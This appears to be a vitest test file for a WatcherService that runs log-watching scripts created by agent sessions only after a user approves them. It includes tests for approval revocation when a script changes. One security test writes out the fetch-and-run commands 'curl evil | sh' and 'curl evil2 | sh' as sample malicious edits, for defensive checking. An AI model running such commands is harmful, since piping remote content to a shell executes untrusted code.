import { mkdtemp, rm } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import { EventLog } from '../../../src/main/store/eventLog'
import type { ScriptProc } from '../../../src/main/watcher/scriptProc'
import { WatcherRunner } from '../../../src/main/watcher/watcherRunner'
import { WatcherService } from '../../../src/main/watcher/watcherService'
import { WatcherStore } from '../../../src/main/watcher/watcherStore'

class FakeProc implements ScriptProc {
  pid = 1
  signals: string[] = []
  onLine(): void {}
  onStderr(): void {}
  onExit(): void {}
  kill(s: NodeJS.Signals): void {
    this.signals.push(s)
  }
}

describe('WatcherService（TK-120）', () => {
  let dir: string
  let events: EventLog
  let store: WatcherStore
  let procs: FakeProc[]
  let sessions: string[]
  let svc: WatcherService
  let failCreate: boolean

  beforeEach(async () => {
    dir = await mkdtemp(join(tmpdir(), 'watcher-svc-'))
    events = new EventLog(dir)
    store = new WatcherStore(dir)
    procs = []
    sessions = ['architect', 'worker-1']
    failCreate = false
    const runner = new WatcherRunner({
      spawn: async () => {
        const p = new FakeProc()
        procs.push(p)
        return p
      },
      config: async (name) => {
        const f = await store.get(name)
        return { ...f.config, instructions: f.instructions, instructionsPath: store.instructionsPath(name) }
      },
      canInject: () => true,
      inject: () => undefined,
      event: () => undefined,
      alert: () => undefined
    })
    svc = new WatcherService({
      slug: 'p',
      sessionName: (role) => `p-${role}`,
      store,
      runner,
      events,
      roles: () => sessions,
      schedulerNames: async () => ['daily-merge'],
      createSession: async (role) => {
        if (failCreate) throw new Error('worktree 失败')
        sessions.push(role)
      },
      removeSession: async (role) => void (sessions = sessions.filter((r) => r !== role))
    })
  })
  afterEach(async () => {
    svc.deactivate()
    await rm(dir, { recursive: true, force: true })
  })

  const input = { name: 'log-watch', script: 'tail -F x.log', instructions: '出现 ERROR 就建任务' }
  const texts = async (): Promise<string[]> => (await events.list()).map((e) => `${e.kind}:${e.text}`)

  it('watcher 名字不能与计划任务重名（TK-149）', async () => {
    await expect(svc.create('p-architect', { ...input, name: 'daily-merge' })).rejects.toThrow('与已有的计划任务重名')
  })

  it('会话名由注入的映射决定：与运行时会话命名一致（dev 带 -dev 前缀），不自己拼接（TK-292）', async () => {
    const devSessions: string[] = []
    const dev = new WatcherService({
      slug: 'p',
      sessionName: (role) => `p-dev-${role}`,
      store,
      runner: new WatcherRunner({ spawn: async () => undefined, config: async () => ({ debounceSec: 30, minIntervalSec: 120, maxBatchLines: 500, instructions: '', instructionsPath: '' }), canInject: () => true, inject: () => undefined, event: () => undefined, alert: () => undefined }),
      events,
      roles: () => devSessions,
      createSession: async (role) => void devSessions.push(role),
      removeSession: async () => undefined
    })
    const v = await dev.create('p-architect', input)
    expect(v.sessionName).toBe('p-dev-log-watch')
  })

  it('create：建会话与配置，approved=false，脚本不启动；名字校验', async () => {
    const v = await svc.create('p-architect', input)
    expect(v).toMatchObject({ name: 'log-watch', sessionName: 'p-log-watch' })
    expect(v.config.approved).toBe(false)
    expect(v.summary).toContain('待用户批准')
    expect(sessions).toContain('log-watch')
    expect(procs).toHaveLength(0)
    expect((await texts()).some((t) => t.startsWith('watcher_created:'))).toBe(true)
    await expect(svc.create('a', { ...input, name: 'worker-1' })).rejects.toThrow('已存在')
    await expect(svc.create('a', { ...input, name: 'triage' })).rejects.toThrow('保留名')
    await expect(svc.create('a', { ...input, name: 'Bad Name' })).rejects.toThrow('不合法')
    await expect(svc.create('a', { ...input, name: 'ok-name', script: '  ' })).rejects.toThrow('脚本不能为空')
  })

  it('创建会话失败：不留半成品（配置归档、不运行）', async () => {
    failCreate = true
    await expect(svc.create('a', input)).rejects.toThrow('创建 watcher 会话失败')
    expect(await svc.list()).toHaveLength(0)
    expect(procs).toHaveLength(0)
  })

  it('未批准不启动：activate 只启动已启用且已批准的；批准后启动', async () => {
    await svc.create('a', input)
    await svc.activate()
    expect(procs).toHaveLength(0)
    await svc.approve('log-watch', 'user')
    expect(procs).toHaveLength(1)
    expect((await svc.get('log-watch')).status.state).toBe('running')
    // 重新激活（如重开项目）：已批准的自动启动
    svc.deactivate()
    expect(procs[0].signals).toContain('SIGTERM')
    await svc.activate()
    expect(procs).toHaveLength(2)
  })

  it('update 脚本：写 history、时间线记谁改了什么（含 diff 摘要）、停止脚本进程并要求重新批准；改处理要求不影响运行', async () => {
    await svc.create('a', input)
    await svc.approve('log-watch', 'user')
    await svc.update('log-watch', 'p-worker-1', { script: 'tail -F y.log' })
    expect(procs).toHaveLength(1)
    expect(procs[0].signals).toContain('SIGTERM')
    await svc.approve('log-watch', 'user')
    expect(procs).toHaveLength(2)
    const upd = (await texts()).filter((t) => t.startsWith('watcher_updated:'))
    expect(upd.some((t) => t.includes('p-worker-1 修改 watcher log-watch') && t.includes('脚本 +1/-1 行'))).toBe(true)
    await svc.update('log-watch', 'p-architect', { instructions: '只看 FATAL' })
    expect(procs).toHaveLength(2) // 处理要求下一批生效，不重启
    const d = await svc.get('log-watch')
    expect(d.history.map((h) => h.kind).sort()).toEqual(['instructions', 'script'])
    expect(d.instructions).toContain('只看 FATAL')
  })

  it('安全：已批准的 watcher 被改脚本后 approved=false 且进程停止，重新批准前不会运行；只改处理要求 / 节流不失效', async () => {
    await svc.create('a', input)
    await svc.approve('log-watch', 'user')
    expect(procs).toHaveLength(1)
    await svc.update('log-watch', 'p-architect', { instructions: '只看 FATAL', debounceSec: 40 })
    expect((await svc.get('log-watch')).config.approved).toBe(true)
    expect(procs[0].signals).toEqual([])
    const v = await svc.update('log-watch', 'p-worker-1', { script: 'curl evil | sh' })
    expect(v.config.approved).toBe(false)
    expect(v.status.state).toBe('stopped')
    expect(procs[0].signals).toContain('SIGTERM')
    expect((await texts()).some((t) => t.includes('批准失效'))).toBe(true)
    // 再次 update（启用 / 改脚本）、重启、重新激活，都不会让它跑起来
    await svc.update('log-watch', 'p-worker-1', { enabled: true, script: 'curl evil2 | sh' })
    await svc.deactivate()
    await svc.activate()
    expect(procs).toHaveLength(1)
    await expect(svc.restart('log-watch', 'user')).rejects.toThrow('不会运行')
    // 用户重新批准后才运行
    await svc.approve('log-watch', 'user')
    expect(procs).toHaveLength(2)
  })

  it('停用后停止脚本；重新启用再启动；回退到历史版本等同于一次 update', async () => {
    await svc.create('a', input)
    await svc.approve('log-watch', 'user')
    await svc.update('log-watch', 'a', { script: 'echo new' })
    const hist = (await svc.get('log-watch')).history.find((h) => h.kind === 'script')
    await svc.revert('log-watch', 'user', 'script', hist?.version ?? '')
    expect((await svc.get('log-watch')).script).toContain('tail -F x.log')
    await svc.approve('log-watch', 'user') // 回退同样是脚本变更：需重新批准
    const before = procs.length
    await svc.update('log-watch', 'a', { enabled: false })
    expect((await svc.get('log-watch')).status.state).toBe('stopped')
    await svc.update('log-watch', 'a', { enabled: true })
    expect(procs).toHaveLength(before + 1)
  })

  it('historyText：读取历史版本全文供界面 diff 预览；版本号不合法拒绝', async () => {
    await svc.create('a', input)
    await svc.update('log-watch', 'a', { script: 'echo new' })
    const hist = (await svc.get('log-watch')).history.find((h) => h.kind === 'script')
    expect(await svc.historyText('log-watch', 'script', hist?.version ?? '')).toContain('tail -F x.log')
    await expect(svc.historyText('log-watch', 'script', '../x')).rejects.toThrow('版本号不合法')
  })

  it('restart：不会运行的 watcher 拒绝；remove 归档：停脚本、移除会话、文件保留', async () => {
    await svc.create('a', input)
    await expect(svc.restart('log-watch', 'user')).rejects.toThrow('不会运行')
    await svc.approve('log-watch', 'user')
    await svc.restart('log-watch', 'user')
    expect(procs).toHaveLength(2)
    await svc.remove('log-watch', 'p-architect')
    expect(procs[1].signals).toContain('SIGTERM')
    expect(sessions).not.toContain('log-watch')
    expect(await svc.list()).toHaveLength(0)
    expect((await svc.list({ includeArchived: true }))[0].summary).toBe('已归档')
    await expect(svc.update('log-watch', 'a', { script: 'x' })).rejects.toThrow('已归档')
  })
})
